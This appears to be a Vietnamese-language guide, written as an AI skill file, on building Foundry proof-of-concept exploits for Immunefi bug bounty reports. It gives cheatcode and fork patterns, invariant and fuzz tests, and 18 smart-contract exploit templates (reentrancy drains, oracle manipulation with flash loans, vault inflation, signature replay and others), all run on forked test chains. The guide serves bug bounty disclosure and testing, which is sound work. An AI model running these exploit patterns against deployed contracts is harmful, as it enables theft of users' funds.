---
name: web3-poc-foundry
description: "Cách viết PoC Foundry chạy được, fork cố định block, cheatcode, 18 mẫu lỗi, invariant/fuzz và debug. Dùng để chuyển nguyên nhân nghi ngờ thành bằng chứng tái hiện."
---

# Viết PoC bằng Foundry

PoC phải cho người đọc chạy lại và thấy trạng thái trước/sau cùng assertion chứng minh vi phạm. Pseudocode hoặc một danh sách bước chưa đủ cho các chương trình yêu cầu test thực thi. Các mẫu dưới là khung cần nối đúng interface/địa chỉ/phiên bản, không mặc nhiên build được trên mọi project.

## Bắt đầu

```bash
# Mẫu chính thức của Immunefi, ưu tiên dùng khi nộp báo cáo
forge init my-poc --template immunefi-team/forge-poc-templates --branch default
forge init my-poc --template immunefi-team/forge-poc-templates --branch reentrancy
forge init my-poc --template immunefi-team/forge-poc-templates --branch flash_loan
forge init my-poc --template immunefi-team/forge-poc-templates --branch price_manipulation

# Hoặc tạo dự án Foundry trống
forge init my-poc
cd my-poc

# Thiết lập .env
echo "MAINNET_RPC_URL=https://eth.llamarpc.com" > .env
echo "BASE_RPC_URL=https://base.llamarpc.com" >> .env
echo "ARB_RPC_URL=https://arb1.arbitrum.io/rpc" >> .env

# Chạy khai thác minh họa trong môi trường kiểm thử
source .env
forge test --match-test testExploit -vvvv --fork-url $MAINNET_RPC_URL
```

## Khung PoC

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "forge-std/console.sol";

/**
 * @title [Tên giao thức] - [Mô tả lỗi]
 * @notice Bằng chứng khai thác để gửi báo cáo Immunefi
 * @dev Minh họa [ảnh hưởng] bằng cách khai thác [nguyên nhân gốc]
 *
 * Hợp đồng có lỗi: [địa chỉ] ([tên])
 * Hàm có lỗi: [tên hàm]
 * Chương trình Immunefi: [URL]
 * Mức độ: [Critical/High/Medium/Low tương ứng nghiêm trọng/cao/trung bình/thấp]
 */

// Giao diện tối thiểu: chỉ khai báo những gì cần dùng
interface IVulnProtocol {
    function deposit(uint256 amount) external;
    function withdraw(uint256 amount) external;
    function balanceOf(address) external view returns (uint256);
}

interface IERC20 {
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

contract ExploitPoC is Test {
    // ============================================================
    // CẤU HÌNH
    // ============================================================
    uint256 constant ATTACK_BLOCK = 18_000_000;  // Cố định block để tái hiện kết quả

    address constant VULN_CONTRACT = 0x...;
    address constant TOKEN = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48; // Địa chỉ USDC

    IVulnProtocol vuln = IVulnProtocol(VULN_CONTRACT);
    IERC20 token = IERC20(TOKEN);

    // ============================================================
    // THIẾT LẬP
    // ============================================================
    function setUp() public {
        vm.createSelectFork(vm.envString("MAINNET_RPC_URL"), ATTACK_BLOCK);
        vm.label(VULN_CONTRACT, "VulnerableProtocol");
        vm.label(TOKEN, "USDC");
        vm.label(address(this), "Attacker");
    }

    // ============================================================
    // KHAI THÁC MINH HỌA
    // ============================================================
    function testExploit() public {
        uint256 attackerBefore = token.balanceOf(address(this));
        uint256 protocolBefore = token.balanceOf(VULN_CONTRACT);

        console.log("=== INITIAL STATE ===");
        console.log("Attacker USDC:  ", attackerBefore);
        console.log("Protocol USDC:  ", protocolBefore);
        console.log("--------------------");

        // Bước 1: [mô tả]
        deal(TOKEN, address(this), 1e6);  // Vốn ban đầu: 1 USDC

        // Bước 2: [mô tả]
        token.approve(VULN_CONTRACT, type(uint256).max);
        vuln.deposit(1e6);

        // Bước 3: [thao tác khai thác]
        // ... phần logic khai thác ...

        uint256 attackerAfter = token.balanceOf(address(this));
        uint256 protocolAfter = token.balanceOf(VULN_CONTRACT);

        console.log("=== FINAL STATE ===");
        console.log("Attacker USDC:  ", attackerAfter);
        console.log("Protocol USDC:  ", protocolAfter);
        console.log("Profit:         ", attackerAfter - attackerBefore);
        console.log("Protocol loss:  ", protocolBefore - protocolAfter);

        assertGt(attackerAfter, attackerBefore, "Exploit failed: no profit");
    }
}
```

Đầu ra mẫu nguồn ghi một test PASS, attacker USDC 100.000→600.000, protocol 5.000.000→4.500.000, chênh 500.000. Các con số là minh họa định dạng. Khi báo cáo, dùng số thực từ test của bạn và chỉ rõ đơn vị/decimals, vốn ban đầu, trả nợ và phí. Assertion đúng mới chứng minh điều nó kiểm tra; test pass do deal/store tự tạo lợi nhuận không chứng minh lỗ hổng.

## Cheatcode theo mục đích

### Đổi danh tính người gọi

```solidity
vm.prank(address who);
// Lời gọi kế tiếp duy nhất đến từ who
// vm.prank(owner); target.setAdmin(attacker);

vm.startPrank(address who);
vm.stopPrank();
// MỌI lời gọi giữa start/stop đến từ who

vm.startPrank(address msgSender, address txOrigin);
// Đặt đồng thời msg.sender và tx.origin

vm.assume(bool condition);
// Bỏ trường hợp fuzz nếu điều kiện sai
```

prank/startPrank mô phỏng caller trong test. Chỉ đặt role/quyền mà người tấn công trong kịch bản có thể đạt; đừng dùng prank admin rồi gọi đó là vượt quyền.

### Chuẩn bị trạng thái

```solidity
vm.deal(address who, uint256 ethAmount);
// Cấp ETH cho địa chỉ bất kỳ trong kiểm thử
// vm.deal(attacker, 10 ether);

deal(address token, address to, uint256 amount);
// Cấp token ERC20 trong kiểm thử; cần kiểm tra khả năng hỗ trợ của hợp đồng cụ thể
// deal(USDC, attacker, 1_000_000e6); — cấp 1 triệu USDC trong môi trường thử mà không cần tài khoản nguồn

vm.store(address target, bytes32 slot, bytes32 value);
// Ghi trực tiếp ô lưu trữ bất kỳ

vm.load(address target, bytes32 slot) returns (bytes32);
// Đọc trực tiếp ô lưu trữ bất kỳ

vm.warp(uint256 timestamp);
// Đặt block.timestamp trong test.
// vm.warp(block.timestamp + 24 hours);

vm.roll(uint256 blockNumber);
// Đặt block.number trong test.
// vm.roll(block.number + 1000);

vm.fee(uint256 basefee);
// Đặt block.basefee

vm.chainId(uint256 id);
// Đặt block.chainid để thử chữ ký giữa các chain
```

deal/warp/roll/store hỗ trợ dựng điều kiện. Ghi rõ đâu là setup, đâu là trạng thái attacker không có quyền sửa trên hệ thật.

### Điều khiển fork

```solidity
vm.createFork(string memory urlOrAlias) returns (uint256 forkId);
vm.createFork(string memory urlOrAlias, uint256 blockNumber) returns (uint256 forkId);
vm.createSelectFork(string memory urlOrAlias, uint256 blockNumber) returns (uint256 forkId);
// Vừa tạo VỪA chọn bản fork — dùng hàm này

vm.selectFork(uint256 forkId);
// Chuyển giữa các bản fork khi kiểm thử nhiều chain

vm.activeFork() returns (uint256);
// Lấy ID bản fork hiện tại

// Mẫu kiểm thử giữa các chain:
uint256 mainnetFork = vm.createFork(vm.envString("MAINNET_RPC_URL"), 18_000_000);
uint256 baseFork = vm.createFork(vm.envString("BASE_RPC_URL"), 5_000_000);
vm.selectFork(mainnetFork);
// Thực hiện thao tác trên mainnet
vm.selectFork(baseFork);
// Thực hiện thao tác trên Base
```

### Snapshot và quay lại

```solidity
uint256 snapshot = vm.snapshot();
// Lưu toàn bộ trạng thái EVM

vm.revertTo(uint256 snapshotId);
// Khôi phục trạng thái đã lưu

// Mẫu thử nhiều hướng tấn công từ cùng trạng thái ban đầu
uint256 snap = vm.snapshot();
// Thử hướng A
vm.revertTo(snap);
// Thử hướng B
```

### Mock lời gọi ngoài

```solidity
vm.mockCall(address callee, bytes calldata data, bytes calldata returnData);
// Giả lập lời gọi tới callee với data để trả returnData

// Ví dụ: giả lập giá Chainlink đã cũ 4 giờ
vm.mockCall(
    PRICE_FEED,
    abi.encodeWithSelector(AggregatorV3Interface.latestRoundData.selector),
    abi.encode(uint80(1), int256(63000e8), uint256(0), block.timestamp - 4 hours, uint80(1))
);

vm.mockCallRevert(address callee, bytes calldata data, bytes calldata revertData);
// Giả lập lời gọi bị revert

vm.clearMockedCalls();
// Xóa toàn bộ cấu hình giả lập
```

Mock phù hợp unit test, nhưng PoC lỗ hổng triển khai phải chứng minh điều kiện ngoài có thể xảy ra thật; không mock bỏ qua đúng lớp bảo vệ đang cần vượt.

### Chữ ký

```solidity
(uint8 v, bytes32 r, bytes32 s) = vm.sign(uint256 privateKey, bytes32 digest);
// Ký giá trị băm bằng khóa riêng
// Cách dùng:
bytes32 hash = keccak256(abi.encodePacked(
    "\x19\x01",
    DOMAIN_SEPARATOR,
    keccak256(abi.encode(PERMIT_TYPEHASH, owner, spender, amount, nonce, deadline))
));
(uint8 v, bytes32 r, bytes32 s) = vm.sign(privateKey, hash);

vm.addr(uint256 privateKey) returns (address);
// Lấy địa chỉ từ khóa riêng
// uint256 key = 0xBEEF; address user = vm.addr(key);

// Tạo địa chỉ kiểm thử có tên:
address attacker = makeAddr("attacker");  // Địa chỉ xác định theo tên và được gắn nhãn
```

### Mong đợi revert/call/event

```solidity
vm.expectRevert();
// Lời gọi kế tiếp PHẢI revert, với bất kỳ lý do nào

vm.expectRevert(bytes4 errorSelector);
// Lời gọi kế tiếp PHẢI revert với selector lỗi tùy biến chỉ định

vm.expectRevert(bytes memory revertData);
// Lời gọi kế tiếp PHẢI revert với dữ liệu chỉ định

vm.expectEmit(bool checkTopic1, bool checkTopic2, bool checkTopic3, bool checkData);
// Kiểm tra sự kiện được phát: PHẢI khai báo kỳ vọng trước lời gọi
vm.expectEmit(true, true, false, true);
emit Transfer(from, to, amount);  // Khai báo sự kiện dự kiến
target.transferFrom(from, to, amount);  // Sau đó mới gọi hàm thực tế

vm.expectCall(address callee, bytes calldata data);
// Kiểm tra callee được gọi với data trong lời gọi kế tiếp
```

### Nhãn giúp đọc trace

```solidity
vm.label(address addr, string memory name);
// Giúp bản truy vết hiển thị USDC thay cho 0xA0b86...
// Luôn gắn nhãn trong setUp():
vm.label(USDC, "USDC");
vm.label(TARGET, "VulnerableVault");
vm.label(attacker, "Attacker");
```

### Assertion

```solidity
assertEq(a, b, "message");    // a == b
assertGt(a, b, "message");    // a > b
assertLt(a, b, "message");    // a < b
assertGe(a, b, "message");    // a >= b
assertLe(a, b, "message");    // a <= b
assertTrue(condition, "msg"); // Điều kiện đúng
assertFalse(condition, "msg");
```

## Mẫu fork

**Cố định block để tái hiện:**

```solidity
function setUp() public {
    vm.createSelectFork(vm.envString("MAINNET_RPC_URL"), 18_000_000);
    vm.label(USDC, "USDC");
    vm.label(TARGET, "Target");
}
```

**Nhiều fork cho kịch bản chữ ký chéo chain:**

```solidity
uint256 mainnetFork;
uint256 arbFork;

function setUp() public {
    mainnetFork = vm.createFork(vm.envString("MAINNET_RPC_URL"), 18_000_000);
    arbFork = vm.createFork(vm.envString("ARB_RPC_URL"), 150_000_000);
}

function testCrossChainReplay() public {
    // Bước 1: Nhận thưởng hợp lệ trên mainnet
    vm.selectFork(mainnetFork);
    bytes memory sig = _getSignature();
    target.claimRewards(amount, sig);

    // Bước 2: Dùng lại cùng chữ ký trên Arbitrum
    vm.selectFork(arbFork);
    target.claimRewards(amount, sig);  // Lẽ ra phải revert; nếu không, kiểm tra lỗi dùng lại chữ ký
    assertGt(IERC20(TOKEN).balanceOf(address(this)), amount * 2 - 1, "Double claim succeeded");
}
```

**Đọc/thay storage trong setup:**

```solidity
// Khóa lưu trữ mapping: keccak256(abi.encode(key, slotNumber))
function getStorageSlotForMapping(address key, uint256 mappingSlot) pure returns (bytes32) {
    return keccak256(abi.encode(key, mappingSlot));
}

// Ghi đè số dư ERC20 thủ công nếu deal() không hoạt động
function overrideBalance(address token, address account, uint256 newBalance) internal {
    bytes32 slot = getStorageSlotForMapping(account, 0); // Thử ô số 0
    vm.store(token, slot, bytes32(newBalance));
    require(IERC20(token).balanceOf(account) == newBalance, "Wrong slot — try slot 1, 2...");
}

// Đọc dữ liệu đóng gói chung ô lưu trữ: địa chỉ và các biến khác
bytes32 packed = vm.load(TARGET, bytes32(uint256(0)));
address owner = address(uint160(uint256(packed)));
uint256 value = uint256(packed) >> 160;
```

## 18 mẫu PoC để học

Nguồn tham khảo [DeFiHackLabs](https://github.com/SunWeb3Sec/DeFiHackLabs), tại mốc nguồn ghi hơn 681 bản tái hiện. Mỗi mẫu cần nối với bất biến và quyền của giao thức cụ thể.

### 1. Thao túng oracle giá

getReserves/slot0 trả giá spot có thể thay trong cùng giao dịch; xem giá đó được dùng tính vay/đổi/thu hồi ra sao.

```solidity
contract OracleManipulationExploit is Test {
    address constant BALANCER_VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;

    function testExploit() public {
        address[] memory tokens = new address[](1);
        tokens[0] = WETH;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 1000 ether;

        IBalancerVault(BALANCER_VAULT).flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(
        address[] memory tokens,
        uint256[] memory amounts,
        uint256[] memory feeAmounts,
        bytes memory
    ) external {
        // Bước 1: Đẩy giá trong pool lên
        IUniswapV2Router(ROUTER).swapExactTokensForTokens(
            1000 ether, 0, path, address(this), block.timestamp
        );

        // Bước 2: Khai thác hàm phụ thuộc giá, ví dụ vay dựa trên giá trị tài sản bảo đảm bị thổi phồng
        ILendingProtocol(TARGET).borrow(TARGET_TOKEN, type(uint256).max);

        // Bước 3: Đưa giá trở lại bằng hoán đổi ngược
        IUniswapV2Router(ROUTER).swapExactTokensForTokens(
            balance, 0, reversePath, address(this), block.timestamp
        );

        // Bước 4: Trả khoản vay nhanh
        IERC20(tokens[0]).transfer(BALANCER_VAULT, amounts[0]);
    }
}
```

Tìm getReserves(), slot0(), latestAnswer().

### 2. Reentrancy cổ điển

Gọi ngoài trước cập nhật trạng thái có thể cho callback dùng giá trị cũ. Tìm call{value:} rồi đọc guard/CEI.

```solidity
contract ReentrancyExploit {
    IVulnerable target;
    uint256 attackAmount = 1 ether;

    constructor(address _target) { target = IVulnerable(_target); }

    function attack() external payable {
        target.deposit{value: attackAmount}();
        target.withdraw(attackAmount);
    }

    receive() external payable {
        if (address(target).balance >= attackAmount) {
            target.withdraw(attackAmount);  // Gọi lại vào hợp đồng trong lúc nhận ETH
        }
    }
}

// Kiểm thử Foundry:
function testReentrancy() public {
    ReentrancyExploit exploit = new ReentrancyExploit(TARGET);
    vm.deal(address(exploit), 1 ether);
    console.log("Protocol balance before:", TARGET.balance);
    exploit.attack();
    console.log("Protocol balance after:", TARGET.balance);
    assertEq(TARGET.balance, 0, "Drain failed");
}
```

### 3. Callback NFT

safeTransferFrom có thể gọi onERC721Received/onERC1155Received; không cần fallback payable để có đường quay lại.

```solidity
contract NFTReentrancyExploit {
    IVulnProtocol target;
    bool attacking;

    function attack() external {
        target.claimReward();  // Giao thức gửi NFT cho hợp đồng thử → kích hoạt onERC721Received
    }

    function onERC721Received(
        address, address, uint256, bytes calldata
    ) external returns (bytes4) {
        if (!attacking) {
            attacking = true;
            target.claimReward();  // Gọi lại trước khi trạng thái được cập nhật
        }
        return this.onERC721Received.selector;
    }
}
```

### 4. Tràn số

Kiểm tra unchecked hoặc Solidity cũ chưa có SafeMath, chứng minh cận không được giữ.

```solidity
function testArithmeticUnderflow() public {
    // Tìm hàm có phép trừ trong khối unchecked
    // Truyền giá trị khiến a < b
    uint256 bigNumber = type(uint256).max;

    vm.expectRevert();  // Trong Solidity 0.8+, phép trừ có kiểm tra sẽ revert ở trường hợp này
    // Nếu không revert, kiểm tra việc tràn số có gây lỗi hay là chủ đích của thiết kế
    target.withdraw(bigNumber);
}
```

### 5. Gọi target/calldata do người dùng chọn

Nếu không ràng buộc đúng đích và hành động, contract có thể dùng chính quyền/token approval của nó cho request khác. Nguồn dẫn LI.FI $10.7M năm 2024 với _swapData/library; đây là ví dụ bối cảnh.

```solidity
function testArbitraryCall() public {
    bytes memory maliciousCalldata = abi.encodeWithSignature(
        "transfer(address,uint256)",
        address(this),
        IERC20(USDC).balanceOf(TARGET)
    );
    target.swap(USDC, maliciousCalldata);  // Kẻ tấn công kiểm soát cả target và calldata
    console.log("Stolen USDC:", IERC20(USDC).balanceOf(address(this)));
    assertGt(IERC20(USDC).balanceOf(address(this)), 0);
}
```

Tìm call/delegatecall và lần dữ liệu target/data từ input.

### 6. Thiếu quyền ở hàm quan trọng

initialize/setOwner/upgrade/mint cần check phù hợp. Không thấy modifier là lý do đọc thêm, quyền có thể trong body/caller.

```solidity
function testMissingAccessControl() public {
    address attacker = makeAddr("attacker");
    vm.prank(attacker);
    try target.initialize(attacker) {
        console.log("SUCCESS: set owner to attacker");
        assertEq(target.owner(), attacker);
    } catch {
        console.log("PROTECTED: reverted as expected");
    }
}
```

### 7. Donation ảnh hưởng giá/share

Chuyển token trực tiếp làm balanceOf(this) tăng mà biến kế toán không ghi nhận tương ứng.

```solidity
function testDonationAttack() public {
    address victim = makeAddr("victim");
    deal(USDC, victim, 1000e6);
    deal(USDC, address(this), 1 + 1_000_000e6);

    // Bước 1: Kẻ tấn công gửi 1 wei → nhận 1 cổ phần
    IERC20(USDC).approve(TARGET, 1);
    target.deposit(1);

    // Bước 2: Chuyển thẳng 1 triệu USDC vào hợp đồng để tăng giá mỗi cổ phần
    IERC20(USDC).transfer(TARGET, 1_000_000e6);

    // Bước 3: Nạn nhân gửi 1000 USDC → bị làm tròn xuống 0 cổ phần
    vm.startPrank(victim);
    IERC20(USDC).approve(TARGET, 1000e6);
    target.deposit(1000e6);
    vm.stopPrank();

    uint256 victimShares = target.balanceOf(victim);
    console.log("Victim shares:", victimShares);  // Bằng 0 nếu mắc lỗi này

    // Bước 4: Kẻ tấn công đổi cổ phần lấy lại cả tài sản của mình và tiền nạn nhân
    target.withdraw(target.balanceOf(address(this)));
    console.log("Attacker final USDC:", IERC20(USDC).balanceOf(address(this)));
    assertGt(IERC20(USDC).balanceOf(address(this)), 1_000_000e6);
}
```

### 8. Token thu phí khi chuyển

Hạch toán amount gửi thay vì lượng thật nhận có thể tạo nghĩa vụ lớn hơn tài sản. Xem balanceBefore/balanceAfter hoặc cơ chế tương đương.

```solidity
contract FeeToken is ERC20 {
    uint256 public feePercent = 1;  // Phí chuyển token là 1%
    function _transfer(address from, address to, uint256 amount) internal override {
        uint256 fee = amount * feePercent / 100;
        super._transfer(from, address(this), fee);
        super._transfer(from, to, amount - fee);
    }
}

function testFeeOnTransfer() public {
    FeeToken feeToken = new FeeToken("FEE", "FEE");
    feeToken.mint(address(this), 1000e18);
    feeToken.approve(TARGET, 1000e18);

    target.deposit(address(feeToken), 1000e18);
    // Giao thức ghi nhận 1000 token nhưng thực nhận 990 vì đã trừ phí 1%
    // Khi rút 1000, giao thức chỉ có 990 tương ứng khoản gửi này → có thể dùng nhầm tiền người khác
    target.withdraw(target.balanceOf(address(this)));
}
```

### 9. Hook ERC777

Token có hook có thể gọi ngược trong quá trình transfer. Phải xem thời điểm hook và trạng thái của giao thức nhận token, không chỉ nói mọi ERC777 đều gây reentrancy.

```solidity
contract ERC777AttackHook is IERC777Recipient {
    IVulnProtocol target;
    bool attacking;

    function tokensReceived(
        address, address from, address,
        uint256 amount, bytes calldata, bytes calldata
    ) external override {
        if (!attacking && amount > 0) {
            attacking = true;
            target.transferFrom(from, address(this), amount);  // Gọi lại trước khi trạng thái được cập nhật
        }
    }
}
```

### 10. Flash loan và governance

Nếu phiếu lấy số dư tức thời thay vì snapshot/quy tắc quá khứ, vốn vay có thể ảnh hưởng đề xuất trong cùng giao dịch.

```solidity
function testGovernanceFlashLoan() public {
    // Bước 1: Vay nhanh token quản trị
    // Bước 2: Bỏ phiếu cho đề xuất độc hại đã tạo từ trước
    IGovernance(TARGET).castVote(proposalId, 1);  // Dùng token đi vay để tạo tỷ lệ đồng ý 100% trong ví dụ
    // Bước 3: Đề xuất được thông qua
    // Bước 4: Trả khoản vay nhanh
    // Bước 5: Thực thi đề xuất độc hại để rút tài sản

    // Điểm cần kiểm tra: có chụp quyền biểu quyết tại lúc tạo đề xuất không?
    // getPastVotes(account, block.number - 1) tránh dùng token vừa vay trong cùng giao dịch để biểu quyết
    // Dùng balanceOf(account) tại thời điểm bỏ phiếu có thể mắc lỗi này
}
```

Tìm balanceOf/getCurrentVotes và đối chiếu getPastVotes hoặc cơ chế snapshot thật.

### 11. Replay chữ ký

Nonce, thời hạn và miền chain/contract cần gắn đúng, nonce tiêu thụ nguyên tử.

```solidity
function testSignatureReplay() public {
    uint256 attackerKey = 0xBEEF;
    address attacker = vm.addr(attackerKey);

    bytes32 messageHash = keccak256(abi.encodePacked(
        attacker, uint256(100e6)
        // Thiếu nonce, chainId và deadline
    ));
    (uint8 v, bytes32 r, bytes32 s) = vm.sign(attackerKey, messageHash);
    bytes memory sig = abi.encodePacked(r, s, v);

    target.withdrawWithSignature(100e6, sig);  // Dùng lần đầu
    target.withdrawWithSignature(100e6, sig);  // Dùng lại chữ ký — có lỗi nếu vẫn thành công trái với thiết kế
}
```

### 12. ERC4626 người gửi đầu tiên

Người đầu có thể làm tỷ lệ share tăng để khoản gửi sau bị làm tròn bất lợi nếu không có phòng vệ phù hợp.

```solidity
function testFirstDepositorInflation() public {
    address victim = makeAddr("victim");
    deal(USDC, victim, 999_999e6);
    deal(USDC, address(this), 1 + 1_000_000e6);

    // Bước 1: Kẻ tấn công gửi 1 wei → nhận 1 cổ phần
    IERC20(USDC).approve(TARGET, 1);
    target.deposit(1, address(this));
    console.log("Attacker shares:", target.balanceOf(address(this)));  // 1

    // Bước 2: Chuyển thêm 1 triệu USDC trực tiếp → 1 cổ phần lúc này có giá xấp xỉ 1 triệu USDC
    IERC20(USDC).transfer(TARGET, 1_000_000e6);

    // Bước 3: Nạn nhân gửi gần 1 triệu USDC → bị làm tròn xuống 0 cổ phần
    vm.startPrank(victim);
    IERC20(USDC).approve(TARGET, 999_999e6);
    target.deposit(999_999e6, victim);
    vm.stopPrank();
    console.log("Victim shares:", target.balanceOf(victim));  // Bằng 0 nếu mắc lỗi này

    // Bước 4: Kẻ tấn công đổi cổ phần → nhận xấp xỉ 2 triệu USDC
    target.redeem(1, address(this), address(this));
    assertGt(IERC20(USDC).balanceOf(address(this)), 1_500_000e6);
}
```

Tìm virtual share/_decimalsOffset hoặc phần bù totalAssets/totalSupply đúng; một “+1” riêng lẻ chưa bảo đảm công thức chống được mọi donation.

### 13. Callback flash swap không xác minh pool

```solidity
contract FlashSwapExploit is IUniswapV2Callee {
    function attack() external {
        IUniswapV2Pair(USDC_ETH_POOL).swap(
            1_000_000e6, 0, address(this), "attack_data"
        );
    }

    function uniswapV2Call(
        address sender, uint amount0, uint amount1, bytes calldata data
    ) external override {
        // *** ĐẶT LOGIC KHAI THÁC TẠI ĐÂY — đang có 1 triệu USDC trong môi trường thử ***
        // Ví dụ gửi làm tài sản bảo đảm rồi vay toàn bộ phần có thể vay

        // Hoàn trả: amount * 1.003, tương ứng phí 0,3% trong ví dụ
        uint256 repayAmount = (1_000_000e6 * 1004) / 1000;
        IERC20(USDC).transfer(USDC_ETH_POOL, repayAmount);
    }
}
```

Xác minh msg.sender/data thuộc pool tin cậy, không chỉ interface đúng.

### 14. Hàm cùng nhóm bỏ modifier

vote bị giới hạn epoch nhưng poke không, có thể lặp cập nhật ngoài nhịp nếu cùng bất biến cần giữ.

```solidity
function testMissingModifierOnSibling() public {
    address user = makeAddr("user");
    deal(address(LOCK_TOKEN), user, 1000e18);

    vm.startPrank(user);
    LOCK_TOKEN.approve(TARGET, 1000e18);
    target.lock(1000e18, 52 weeks);
    uint256 tokenId = target.tokenOfOwnerByIndex(user, 0);

    target.vote(tokenId, pools, weights);  // Một lần mỗi epoch, có kiểm tra bảo vệ

    // poke() thiếu giới hạn theo epoch → gọi lặp để rút phần thưởng
    for (uint i = 0; i < 10; i++) {
        target.poke(tokenId);
    }

    console.log("Claimed via poke spam:", REWARD_TOKEN.balanceOf(user));
    vm.stopPrank();
}
```

### 15. Biên epoch

Đọc cả lớn hơn và bằng: nếu bằng là trường hợp hợp lệ mà điều kiện loại, hành vi cuối có kẹt/sai kế toán không?

```solidity
function testBoundaryCondition() public {
    uint256 currentPeriod = target.currentPeriod();
    vm.warp(target.periodEnd(currentPeriod));  // Đặt thời gian đúng mốc kết thúc

    // Lúc này endPeriod == nextClaimablePeriod
    // LỖI: dấu > bỏ sót trường hợp bằng nhau → rơi vào nhánh sai → nhận thưởng tiếp
    target.claim();
    target.claim();  // Lẽ ra phải revert nhưng có thể thành công đúng tại giá trị biên

    console.log("Double claimed at exact boundary");
}
```

### 16. ETH bị buộc gửi vào

Logic dựa tuyệt đối address(this).balance có thể lệch khi ETH tới ngoài luồng deposit; nguồn dùng selfdestruct để minh họa.

```solidity
contract ForceFeeder {
    constructor(address target) payable {
        selfdestruct(payable(target));
    }
}

function testForceFeed() public {
    new ForceFeeder{value: 1 ether}(TARGET);
    // Lúc này address(this).balance > 0 ngay cả khi chưa ai gửi tiền
    // Phá vỡ giả định số dư ETH luôn bằng tổng tiền gửi được ghi nhận
}
```

Đối chiếu semantics selfdestruct/chain hiện tại khi áp dụng, không cần thực sự xóa mã mục tiêu để minh họa forced ETH.

### 17. Frontrun permit

permit được gửi riêng trước có thể tiêu nonce khiến permitAndDeposit revert. Kiểm tra cơ chế nhận allowance đã được cấp hoặc try/catch đúng, thay vì kết luận cứ thiếu try/catch là lỗi.

```solidity
function testPermitFrontrun() public {
    uint256 userKey = 0xABCD;
    address user = vm.addr(userKey);
    deal(USDC, user, 1000e6);

    (uint8 v, bytes32 r, bytes32 s) = _createPermitSig(
        userKey, TARGET, 1000e6, block.timestamp + 3600
    );

    // Kẻ tấn công gửi trước và sử dụng chữ ký trước giao dịch người dùng
    IERC20Permit(USDC).permit(user, TARGET, 1000e6, block.timestamp + 3600, v, r, s);

    // permitAndDeposit của người dùng gặp lỗi: toàn bộ giao dịch thất bại hay deposit vẫn chạy được?
    vm.prank(user);
    vm.expectRevert();  // Là lỗi DoS nếu việc này thực sự khiến toàn bộ giao dịch bị revert
    target.permitAndDeposit(1000e6, block.timestamp + 3600, v, r, s);
}
```

### 18. Điều kiện luôn đúng

Biến so chính nó hoặc điều kiện mặc nhiên đúng theo kiểu dữ liệu không bảo vệ như ý định.

```solidity
function testTautologyCheck() public {
    // Ví dụ require(sourceRoot == sourceRoot) luôn vượt kiểm tra
    // Hoặc uint256 x; require(x >= 0); luôn đúng vì uint không âm

    // Đưa dữ liệu hoàn toàn sai để kiểm chứng; nếu require vẫn qua, điều kiện có thể luôn đúng
    bytes32 fakeRoot = keccak256("completely_wrong_data");
    bytes32 fakeProof = keccak256("fake_proof");

    bool result = target.verify(fakeRoot, fakeProof);
    assertTrue(result, "Tautology: verify always returns true — bug confirmed");
}
```

```bash
grep -rn "require\|assert" contracts/ | python3 -c "
import sys, re
for l in sys.stdin:
    if re.search(r'\b(\w{4,})\b.*==.*\b\1\b', l):
        print(l.strip())
"
grep -rn ">= 0" contracts/ | grep "uint"  # uint luôn >= 0
```

## Invariant và fuzz

Invariant kiểm tra thuộc tính qua nhiều chuỗi thao tác, cần handler tạo hành động hợp lệ và tài khoản/nguồn vốn đúng:

```solidity
// Kiểm thử bất biến: Foundry gọi ngẫu nhiên các chuỗi hàm,
// rồi kiểm tra những điều kiện phải luôn đúng sau mỗi chuỗi

contract VaultInvariantTest is Test {
    IVault vault;
    address[] users;

    function setUp() public {
        vm.createSelectFork(vm.envString("MAINNET_RPC_URL"), 18_000_000);
        vault = IVault(VAULT_ADDR);
        for (uint i = 0; i < 3; i++) {
            users.push(makeAddr(string(abi.encodePacked("user", i))));
        }
        targetContract(address(vault));
    }

    // Bất biến: vault không thiếu tài sản so với nghĩa vụ phải trả
    function invariant_notInsolvent() public view {
        assertGe(vault.totalAssets(), vault.totalSupply());
    }

    // Bất biến: tổng số dư người dùng == totalSupply
    function invariant_balancesSumToSupply() public view {
        uint256 sum;
        for (uint i = 0; i < users.length; i++) {
            sum += vault.balanceOf(users[i]);
        }
        assertEq(sum, vault.totalSupply());
    }

    // Bất biến của mô hình ví dụ: không có cổ phần miễn phí, tiền gốc luôn tương ứng 1:1
    function invariant_noPhantomShares() public view {
        assertEq(vault.totalAssets(), vault.totalSupply());
    }
}
```

Cấu hình mẫu foundry.toml:

```toml
[profile.default]
src = "src"
out = "out"
libs = ["lib"]
solc_version = "0.8.20"
optimizer = true
optimizer_runs = 200
evm_version = "cancun"

[fuzz]
runs = 256
seed = 1
max_global_rejects = 65536

[invariant]
runs = 256
depth = 32  # Số lần gọi hàm trong mỗi lượt chạy

[rpc_endpoints]
mainnet = "${MAINNET_RPC_URL}"
base = "${BASE_RPC_URL}"
arbitrum = "${ARB_RPC_URL}"
```

Fuzz kiểm tra nhiều giá trị tham số, chú ý bound/assume không loại mất trường hợp biên cần tìm:

```solidity
function testFuzz_deposit(uint256 amount) public {
    amount = bound(amount, 1, 1_000_000e6);  // Giới hạn đầu vào trong khoảng hợp lý

    deal(USDC, address(this), amount);
    IERC20(USDC).approve(TARGET, amount);
    target.deposit(amount);

    // Bất biến mong muốn: tiền gửi khác 0 không được âm thầm tạo ra 0 cổ phần
    assertGt(target.balanceOf(address(this)), 0, "Zero shares for non-zero deposit");
}
```

## Debug

**Console log trạng thái/đơn vị:**

```solidity
import "forge-std/console.sol";

console.log("Balance:", amount);
console.log("Address:", addr);
console.log("Bool:", flag);
console.logBytes(rawBytes);

// Mẫu chứng minh lợi nhuận thường dùng trong báo cáo Immunefi:
uint256 before = IERC20(TOKEN).balanceOf(address(this));
// Thực hiện khai thác minh họa...
uint256 after_ = IERC20(TOKEN).balanceOf(address(this));
console.log("=== BEFORE ===");
console.log("Attacker:", before);
console.log("=== AFTER ===");
console.log("Attacker:", after_);
console.log("Profit:", after_ - before);
assertGt(after_, before, "No profit made");
```

**Cast để điều tra bằng dữ liệu chain:**

```bash
# Gọi hàm chỉ đọc
